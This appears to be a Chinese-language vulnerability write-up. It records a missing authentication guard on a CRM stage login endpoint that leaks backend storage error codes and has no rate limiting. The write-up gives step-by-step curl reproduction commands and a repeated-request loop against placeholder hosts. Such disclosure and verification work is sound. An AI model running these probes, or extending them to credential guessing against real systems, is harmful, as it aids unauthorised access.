# KStore CRM stage `/v1/users/b2b/login` 漏挂鉴权守卫

> 同根同源的另一条已入库：`POST /v1/users/b2b/refresh`（kb code `kstore-crm-b2b-refresh-route-missing-auth-guard`）。
> 两者属同一 `/v1/users/b2b/*` 独立挂载子树的两处独立漏挂，**判据不同**：
> refresh 用「空值 400 → 非空值 500」分叉；本条 login 用「基线 103B unauthenticated → 141B failed to login」的响应族偏离 + prod/stage 双主机对照。

## 0. 一句话结论

`stage-platform-<brand>-crm.<domain>` 的 `POST /v1/users/b2b/login` 没有挂鉴权守卫：
零凭据提交任意 `email/password` 即穿过守卫进入 login handler，返回体从该主机的全局门形状
（`401｜103B｜{"error":"unauthenticated"}`）变成 `401｜141B｜{"error":"failed to login: Code: 530, Message: error code: 1016"}`，
明文泄露内部方法语义与上游存储层错误码。

同源 prod 主机同端点被守卫前置拦成 `401｜111B｜{"error":"Authentication required"}`，
handler 未执行 —— 这是判定「stage 独有缺口而非设计如此」的关键阴性对照。

**边界**：未取得 accessToken / refreshToken / Cookie / 会话；未读出任何业务数据；
响应不随账号存在性分叉（不是枚举 oracle）；所有形态均 401（不是登录绕过）。

## 1. 前置条件

- 零账号 / 零 Cookie / 零 Authorization / 零 Bearer。
- 能访问 Cloudflare 前置的主机即可，**不必** `--resolve` 直连源站。
- `curl --noproxy '*'`（本机 mitm 代理会改写响应体 —— 本类目标最常见的假阴性来源）。
- 目标主机命名：`stage-platform-<brand>-crm.<domain>`；prod 同源为 `prod-platform-<brand>-crm.<domain>`。

## 2. 复现步骤（五步，缺一不可）

```bash
S=https://stage-platform-<brand>-crm.<domain>
P=https://prod-platform-<brand>-crm.<domain>
```

### 2.1 建立该主机的全局鉴权墙基线

```bash
curl -sS --noproxy '*' -H 'Content-Type: application/json' \
  -o /tmp/b.txt -w '%{http_code} %{size_download}\n' "$S/v1/zz-rand-9f3a2c"
cat /tmp/b.txt
# 期望 401 103
# {"error":"unauthenticated","errCode":"UNAUTHORIZED","requestId":"..."}
```

这一步必须做：后面判定「是否穿过守卫」看的是响应体**偏离**这个基线，而不是 401 本身。

### 2.2 主判据：匿名打 login，body 偏离基线

```bash
curl -sS --noproxy '*' -H 'Content-Type: application/json' \
  -X POST "$S/v1/users/b2b/login" \
  --data-binary '{"email":"a@b.c","password":"x"}' \
  -w '\n[%{http_code} %{size_download}B]\n'
# 期望 401 141
# {"error":"failed to login: Code: 530, Message: error code: 1016",
#  "errCode":"UNAUTHORIZED","requestId":"e68c57f4-..."}
```

判据：同一个 401，但体内 `error` 从 `unauthenticated` 变成 `failed to login: ...`，
size 从 103 变成 141 —— 请求已穿过守卫、进入 login handler，并明文带出上游存储层错误码
（`Code: 530` / `error code: 1016`）。run1/2/3 逐字节同形（仅 requestId 不同）。

### 2.3 字段契约（证明 handler 真实解析请求体，不是兜底页）

```bash
# 空 body
curl -sS --noproxy '*' -X POST "$S/v1/users/b2b/login"
#   期望 400 90  {"error":"EOF","errCode":"BAD_REQUEST"}

# {} / 缺字段 / 字段名变体
for b in '{}' '{"email":"a@b.c"}' '{"password":"x"}' \
         '{"userName":"a","password":"x"}' '{"emailAddress":"a@b.c","password":"x"}'; do
  printf '%s -> ' "$b"
  curl -sS --noproxy '*' -H 'Content-Type: application/json' \
    -X POST "$S/v1/users/b2b/login" --data-binary "$b" \
    -o /dev/null -w '%{http_code} %{size_download}\n'
done
#   期望全部 400 118  {"error":"email and password are required"}
```

字段名严格为 `email` / `password`（camelCase 与 userName/emailAddress 都不被接受）。

### 2.4 阴性对照：同源 prod 主机（决定性证据）

```bash
curl -sS --noproxy '*' -H 'Content-Type: application/json' \
  -X POST "$P/v1/users/b2b/login" \
  --data-binary '{"email":"a@b.c","password":"x"}' \
  -w '\n[%{http_code} %{size_download}B]\n'
# 期望 401 111
# {"error":"Authentication required","errCode":"UNAUTHORIZED","requestId":"..."}
```

prod 侧 handler 未执行 → 守卫在位。stage 侧偏离是该主机独有的守卫缺失，不是全局设计。

### 2.5 无速率限制 / 非枚举 oracle

```bash
for i in $(seq 1 15); do
  curl -sS --noproxy '*' -H 'Content-Type: application/json' \
    -X POST "$S/v1/users/b2b/login" \
    --data-binary '{"email":"a@b.c","password":"x"}' \
    -o /dev/null -w '%{http_code} %{size_download} %{time_total}\n'
done
# 实测 15×401、size 恒 141、单次 0.228–0.415s，无 429 / 无 Retry-After，响应头无 Set-Cookie
```

账号存在性对照：已存在员工邮箱 vs 随机不存在邮箱各 3 次，全部 `401｜141`、耗时 0.227–0.252s，
无稳定时间差分叉 → **不能**做账号枚举 oracle。

## 3. 判据速查

| 现象 | 结论 |
|---|---|
| 基线 `401｜103B｜unauthenticated` | 该主机全局门在位，作为偏离基准 |
| login `401｜141B｜failed to login: Code: 530 ...` | **缺口成立**：穿过守卫进 handler + 内部错误泄露 |
| `{}` → `400｜118B｜email and password are required` | handler 真实做字段级校验 |
| prod 同端点 `401｜111B｜Authentication required` | 守卫在位的阴性对照 |
| stage 也返回 `111B｜Authentication required` | 守卫已补 → 本条证伪 |
| 响应出现 `Set-Cookie` 或 accessToken/refreshToken | 则性质升级（登录绕过/会话下发），需重新定级 |

同子树相邻端点旁证（同形态缺口）：`POST /v1/users/b2b/refresh {"refresh_token":"zz9f2a"}` →
`500｜158B｜{"error":"failed to refresh token: Code: 530, Message: error code: 1016"}`。
另注意 `/v1` 之外的随机路径返回 `404｜19B "404 page not found"`，`/v1` 之下的随机路径返回 `401｜103B` ——
不要用 19B 判断「路由未注册」。

## 4. 失败时的常见原因

| 回显 | 原因 / 处置 |
|---|---|
| `401｜103B｜unauthenticated` 对 login | 打到了没挂 login 的路径/主机，或该环境未部署该路由；先确认 Host 与 `/v1/users/b2b/login` 拼写 |
| `401｜111B｜Authentication required` | 守卫已补齐，本条证伪（或打到了 prod） |
| `400｜90B｜EOF` | 忘了 `-H 'Content-Type: application/json'` 或 body 为空 |
| `400｜118B｜email and password are required` | 字段名不是 `email`/`password` |
| 响应体是 HTML / 乱码 | 走了本机 mitm 代理，补 `--noproxy '*'` |
| 想拿会话 | 本条不可行：全部形态 401、无 Set-Cookie；不要把「进了 handler」误读成「登录成功」 |

## 5. 影响边界

已证实：匿名可反复触发 login handler 的后端认证存储层调用；内部方法语义与上游错误码明文泄露；无速率限制。
未证实：账号枚举、登录绕过、口令强度可利用性（本轮按意图不做字典）。